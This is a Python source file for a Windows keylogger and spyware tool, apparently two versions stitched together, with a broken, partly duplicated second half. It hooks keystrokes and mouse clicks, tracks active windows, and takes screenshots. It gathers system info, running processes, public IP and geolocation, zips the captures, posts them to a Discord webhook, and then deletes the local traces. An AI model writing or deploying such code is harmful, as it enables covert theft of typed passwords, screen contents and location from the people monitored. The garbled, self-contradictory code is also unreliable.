import os
from dotenv import load_dotenv
import subprocess
from datetime import datetime
import time
import platform
import pyautogui
import win32gui

load_dotenv()

SCREENSHOT_INTERVAL= 1
REPORT_INTERVAL= 10import platform
import subprocess
import time
import io
import requests
import pyautogui
import win32gui
from pynput import keyboard, mouse
from datetime import datetime
import os
import shutil
import zipfile
import threading
from dotenv import load_dotenv

# Load environment variables
load_dotenv()

# Configuration
SCREENSHOT_INTERVAL = 10
REPORT_INTERVAL = 60
BASE_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "Captures")
SCREEN_DIR = os.path.join(BASE_DIR, "Screen")
SCREENSHOTS_DIR = os.path.join(SCREEN_DIR, "Screenshots")
KEY_DIR = os.path.join(BASE_DIR, "Key")
MOUSE_DIR = os.path.join(BASE_DIR, "Mouse")
ACTIVITY_DIR = os.path.join(BASE_DIR, "Activity")
GENERAL_DIR = os.path.join(BASE_DIR, "General Info")

WEBHOOK_URL = os.getenv("WEBHOOK_URL")

if not WEBHOOK_URL:
    print("Error: WEBHOOK_URL not found in .env file.")
    exit(1)

# State & Locks
data_lock = threading.Lock()
keys_buffer = []
mouse_buffer = []
activity_buffer = []
last_window_title = ""
last_keystroke_window = ""

# Ensure directories exist
def setup_directories():
    if not os.path.exists(BASE_DIR):
        os.makedirs(SCREENSHOTS_DIR)
        os.makedirs(KEY_DIR)
        os.makedirs(MOUSE_DIR)
        os.makedirs(ACTIVITY_DIR)
        os.makedirs(GENERAL_DIR)
    else:
        if not os.path.exists(SCREENSHOTS_DIR): os.makedirs(SCREENSHOTS_DIR)
        if not os.path.exists(KEY_DIR): os.makedirs(KEY_DIR)
        if not os.path.exists(MOUSE_DIR): os.makedirs(MOUSE_DIR)
        if not os.path.exists(ACTIVITY_DIR): os.makedirs(ACTIVITY_DIR)
        if not os.path.exists(GENERAL_DIR): os.makedirs(GENERAL_DIR)

setup_directories()

def get_general_info():
    info = []
    ts = get_timestamp()
    info.append(f"Timestamp: {ts}\n")
    
    # System Info (Detailed)
    try:
        if platform.system() == "Windows":
             sys_info = subprocess.check_output("systeminfo", shell=True).decode("utf-8", errors="ignore")
        else:
             sys_info = subprocess.check_output(["uname", "-a"]).decode("utf-8", errors="ignore")
        info.append(f"--- System Information ---\n{sys_info}")
    except Exception as e:
        info.append(f"Error getting sys info: {e}\n")

    # IP & Location
    ip_info = ""
    try:
        ip = requests.get('https://api.ipify.org', timeout=5).text
        ip_info += f"Public IP: {ip}\n"
        try:
            loc_data = requests.get(f'https://ipinfo.io/{ip}/json', timeout=5).json()
            ip_info += f"Location: {loc_data.get('city')}, {loc_data.get('region')}, {loc_data.get('country')}\n"
            ip_info += f"Org: {loc_data.get('org')}\n"
        except:
            pass
        info.append(f"--- Network ---\n{ip_info}")
    except Exception as e:
        info.append(f"Error getting IP: {e}\n")

    # Processes
    try:
        # Windows tasklist
        if platform.system() == "Windows":
            tasks = subprocess.check_output("tasklist", shell=True).decode("utf-8", errors="ignore")
            info.append(f"--- Active Processes ---\n{tasks}")
        else:
             # Unix ps
             tasks = subprocess.check_output(["ps", "aux"]).decode("utf-8", errors="ignore")
             info.append(f"--- Active Processes ---\n{tasks}")
    except Exception as e:
        info.append(f"Error getting processes: {e}")
        
    return "\n".join(info)

def get_timestamp():
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S")

def get_file_timestamp():
    return datetime.now().strftime("%Y-%m-%d_%H-%M-%S-%f")[:-3]

def capture_screenshot(reason="interval"):
    try:
        ts = get_file_timestamp()
        filename = f"screen_{ts}_{reason}.jpg"
        filepath = os.path.join(SCREENSHOTS_DIR, filename)
        pyautogui.screenshot().save(filepath, "JPEG", quality=40)
    except Exception as e:
        print(f"Screenshot failed: {e}")

def secure_delete(path):
    try:
        if os.path.isfile(path):
            os.remove(path)
        elif os.path.isdir(path):
            shutil.rmtree(path)
    except Exception:
        pass

# -------- Listeners --------

def on_key_press(key):
    global keys_buffer, last_keystroke_window
    
    # Check window context
    try:
        current_window = get_active_window()
    except:
        current_window = "Unknown"

    with data_lock:
        if current_window != last_keystroke_window:
            keys_buffer.append(f"\n\n[App: {current_window}]\n")
            last_keystroke_window = current_window

        try:
            if hasattr(key, 'char') and key.char:
                keys_buffer.append(key.char)
            elif key == keyboard.Key.space:
                keys_buffer.append(' ')
            elif key == keyboard.Key.enter:
                keys_buffer.append('\n')
                threading.Thread(target=capture_screenshot, args=("enter",)).start()
            elif key == keyboard.Key.shift or key == keyboard.Key.shift_r:
                pass
            elif key == keyboard.Key.backspace:
                 keys_buffer.append('[BACKSPACE]')
            elif key == keyboard.Key.ctrl_l or key == keyboard.Key.ctrl_r:
                keys_buffer.append('[CTRL]')
            elif key == keyboard.Key.alt_l or key == keyboard.Key.alt_r:
                keys_buffer.append('[ALT]')
            else:
                keys_buffer.append(f'[{key.name.upper()}]')
        except AttributeError:
             pass

def on_click(x, y, button, pressed):
    global mouse_buffer, keys_buffer
    if pressed:
        ts = get_timestamp()
        with data_lock:
            # Log coordinate
            mouse_buffer.append(f"[{ts}] Clicked at ({x}, {y})")
            # Inject into keystrokes
            keys_buffer.append(" [mouse_clicked] ")
        
        # Trigger screenshot on separate thread to avoid blocking listener
        threading.Thread(target=capture_screenshot, args=("click",)).start()

# -------- Monitors --------

# -------- Active window --------

def get_active_window():
    try:
        window = win32gui.GetForegroundWindow()
        title = win32gui.GetWindowText(window)
        if not title:
             return "Unknown"
        return title
    except Exception:
        return "Unknown"

def window_monitor():
    global last_window_title, activity_buffer
    while True:
        try:
            current_window = get_active_window()
            
            with data_lock:
                if current_window != last_window_title and current_window != "Unknown":
                    last_window_title = current_window
                    ts = get_timestamp()
                    activity_buffer.append(f"[{ts}] Active: {current_window}")
                    # Trigger screenshot on window switch
                    threading.Thread(target=capture_screenshot, args=("switch",)).start()
        except Exception:
            pass
        time.sleep(0.1)

def interval_screenshot_monitor():
    while True:
        time.sleep(SCREENSHOT_INTERVAL)
        capture_screenshot("interval")

# -------- Reporting --------

def send_report():
    global keys_buffer, mouse_buffer, activity_buffer
    
    # 1. Prepare Data
    with data_lock:
        if not keys_buffer and not mouse_buffer and not activity_buffer and not os.listdir(SCREENSHOTS_DIR):
             # Nothing to report
             return

        keys_data = "".join(keys_buffer)
        mouse_data = "\n".join(mouse_buffer)
        activity_data = "\n".join(activity_buffer)
        
        # Clear buffers
        keys_buffer = []
        mouse_buffer = []
        activity_buffer = []

    # Write to files
    with open(os.path.join(KEY_DIR, "keys.txt"), "w", encoding="utf-8") as f:
        f.write(keys_data)
    with open(os.path.join(MOUSE_DIR, "clicks.txt"), "w", encoding="utf-8") as f:
        f.write(mouse_data)
    with open(os.path.join(ACTIVITY_DIR, "activity.txt"), "w", encoding="utf-8") as f:
        f.write(activity_data)

    # General Info
    gen_info = get_general_info()
    with open(os.path.join(GENERAL_DIR, "info.txt"), "w", encoding="utf-8") as f:
        f.write(gen_info)

    ts_file = get_file_timestamp()
    # Use absolute path for zip, adjacent to Captures folder
    zip_filename = os.path.join(os.path.dirname(BASE_DIR), f"archive_{ts_file}.zip")

    # 2. Find latest screenshot for preview
    latest_screenshot = None
    try:
        screenshots = sorted([os.path.join(SCREENSHOTS_DIR, f) for f in os.listdir(SCREENSHOTS_DIR)], key=os.path.getmtime)
        if screenshots:
            latest_screenshot = screenshots[-1]
    except Exception:
        pass

    # 3. Message Body
    message = f"**📊 Report {ts_file}**\n"
    
    # Limit sizes to fit Discord 2000 char limit
    if len(keys_data) > 800: keys_data = keys_data[:800] + "... (truncated)"
    if len(mouse_data) > 400: mouse_data = mouse_data[:400] + "... (truncated)"
    if len(activity_data) > 400: activity_data = activity_data[:400] + "... (truncated)"

    # Extract just key System Info (OS, IP) for the message
    try:
        # Filter for key lines from gen_info (which contains full systeminfo output now)
        summary_lines = []
        for line in gen_info.splitlines():
            l = line.strip()
            if l.startswith("OS Name:") or l.startswith("OS Version:") or l.startswith("System Manufacturer:") or l.startswith("Public IP:") or l.startswith("Location:"):
                summary_lines.append(l)
        
        summary = "\n".join(summary_lines)
        if not summary: 
            summary = "See info.txt in zip for details."
            
        message += f"**ℹ️ System:**\n```\n{summary}\n```\n"
    except:
        message += "**ℹ️ General Info** captured.\n"

    if keys_data:
        message += "**⌨️ Keystrokes:**\n```\n" + keys_data + "\n```\n"
    if mouse_data:
        message += "**🖱️ Mouse Clicks:**\n```\n" + mouse_data + "\n```\n"
    if activity_data:
         message += "**🖥️ Process Activity:**\n```\n" + activity_data + "\n```\n"

    # Final safety truncate
    if len(message) > 1900:
        message = message[:1900] + "\n... (message too long, full logs in zip)"

    # 4. Create Zip
    try:
        with zipfile.ZipFile(zip_filename, 'w', zipfile.ZIP_DEFLATED) as zipf:
            for root, dirs, files in os.walk(BASE_DIR):
                for file in files:
                    file_path = os.path.join(root, file)
                    arcname = os.path.relpath(file_path, BASE_DIR)
                    zipf.write(file_path, arcname)
    except Exception as e:
        print(f"Failed to create zip: {e}")
        return

    # 5. Send Preview + Text (With all screenshots)
    try:
        screenshots = sorted([os.path.join(SCREENSHOTS_DIR, f) for f in os.listdir(SCREENSHOTS_DIR)], key=os.path.getmtime)
        
        files = {}
        batch_screenshots = screenshots[-10:] 
        
        opened_files = []
        for i, sc in enumerate(batch_screenshots):
            f_handle = open(sc, "rb")
            opened_files.append(f_handle)
            files[f"file{i}"] = (os.path.basename(sc), f_handle, "image/jpeg")
        
        requests.post(WEBHOOK_URL, data={"content": message}, files=files)
        
        for f in opened_files:
            f.close()
            
    except Exception as e:
        print(f"Failed to send text/preview: {e}")

    # 6. Send Zip
    try:
        with open(zip_filename, 'rb') as f:
             requests.post(WEBHOOK_URL, data={"content": "🗄️ **Full Archive**"}, files={"file": f})
    except Exception as e:
        print(f"Failed to send zip: {e}")

    # 7. Cleanup
    secure_delete(zip_filename)
    # Re-create structure clean
    secure_delete(BASE_DIR)
    setup_directories()

def report_loop():
    while True:
        time.sleep(REPORT_INTERVAL)
        try:
            send_report()
        except Exception as e:
            print(f"Report error: {e}")

import atexit
import signal
import sys

# ... (keep existing imports)

# -------- Cleanup on Exit --------

def cleanup_on_exit():
    print("\nStopping monitor... Cleaning up...")
    secure_delete(BASE_DIR)
    # Also clean up any stray zip files
    try:
        parent_dir = os.path.dirname(BASE_DIR)
        for f in os.listdir(parent_dir):
            if f.startswith("archive_") and f.endswith(".zip"):
                secure_delete(os.path.join(parent_dir, f))
    except Exception:
        pass

atexit.register(cleanup_on_exit)
signal.signal(signal.SIGTERM, lambda signum, frame: sys.exit(0))
signal.signal(signal.SIGINT, lambda signum, frame: sys.exit(0))

# -------- Main Execution --------

if __name__ == "__main__":
    # Start Listeners
    print("Starting hooks...")
    keyboard.Listener(on_press=on_key_press, daemon=True).start()
    mouse.Listener(on_click=on_click, daemon=True).start()

    # Start Monitors
    print("Starting monitors...")
    threading.Thread(target=window_monitor, daemon=True).start()
    threading.Thread(target=interval_screenshot_monitor, daemon=True).start()

    # Start Reporting
    print("Starting reporter...")
    report_loop()

BASE_DIR= os.path.join(os.path.dirname(os.path.abspath(__file__)), "Captures")
GENERAL_DIR = os.path.join(BASE_DIR, "General Info")
WEBHOOK_URL= os.getenv("WEBHOOK_URL")

if not WEBHOOK_URL:
    print("Error: Webhook not present inthe .env file")
    exit(1)

def setup_directories():
    folders= ["Screenshots", "Activity", "General Info"]
    for folder in folders:
        os.makedirs(os.path.join(BASE_DIR, folder), exist_ok= True)

setup_directories();

def get_timestamp():
    return datetime.now().strftime("%d-%m-%Y %H:%M:%S:%f")

def get_file_timestamp():
    return datetime.now().strftime("%d-%m-%Y_%H-%M-%S-%f")[:-3]

def get_general_info():
    try:
        if platform.system() == "Windows":
            msinfoFile= "msinfo32.txt"
            dxdiagFile= "dxdiag.txt"

            #Get the msinfo32 output in text file
            subprocess.run(["msinfo32", "/report", os.path.join(GENERAL_DIR, msinfoFile)], check= True, timeout= 180, creationflags=subprocess.CREATE_NO_WINDOW)
            print("[+] recorded the msinfo32 file")

            #Get the dxdiag output in text file
            subprocess.run(["dxdiag", "/t", os.path.join(GENERAL_DIR, dxdiagFile)], check= True, timeout= 180, creationflags=subprocess.CREATE_NO_WINDOW)
            print("[+] recorded the dxdiag file")
        
    #     else:
    #         # Non-Windows → write everything into one file
    #         info_path = os.path.join(GENERAL_DIR, "unix_info.txt")

    #         with open(info_path, "w", encoding="utf-8") as f:

    #             def run_cmd(cmd, title):
    #                 try:
    #                     output = subprocess.check_output(cmd, stderr=subprocess.DEVNULL).decode("utf-8", errors="ignore")
    #                     f.write(f"\n===== {title} =====\n\n{output}\n")
    #                 except:
    #                     f.write(f"\n===== {title} =====\n\n[Failed]\n")

    #             run_cmd(["uname", "-a"], "System Info")
    #             run_cmd(["hostname"], "Hostname")
    #             run_cmd(["whoami"], "Current User")
    #             run_cmd(["uptime"], "Uptime")
    #             run_cmd(["df", "-h"], "Disk Usage")
    #             run_cmd(["free", "-h"], "Memory Usage")      # Linux
    #             run_cmd(["ps", "aux"], "Running Processes")

    #     print(f"[+] General info collected at {get_timestamp()}")

    except Exception as e:
        print(f"[!] Error collecting system info: {e}")


def capture_screenshot(reason="interval"):
    SCREENSHOTS_DIR = os.path.join(BASE_DIR, "Screenshots")
    try:
        os.makedirs(SCREENSHOTS_DIR, exist_ok=True)

        ts= get_file_timestamp()
        filename = f"screen_{ts}_{reason}.jpg"
        filepath = os.path.join(SCREENSHOTS_DIR, filename)
        
        pyautogui.screenshot().save(filepath, "JPEG", quality= 40)
        
        print(f"[+] Screenshot saved: {filename}")
    
    except Exception as e:
        print(f"[!] Screenshot failed: {e}")


def send_report():
    try:
        get_general_info()
        capture_screenshot()
        capture_keystrokes()

    except Exception as e:
        print(f"Report error: {e}")

def report_loop():
    while True:
        time.sleep(REPORT_INTERVAL)
        try:
            send_report()
        except Exception as e:
            print(f"Report error: {e}")

if __name__ == "__main__":
    report_loop()
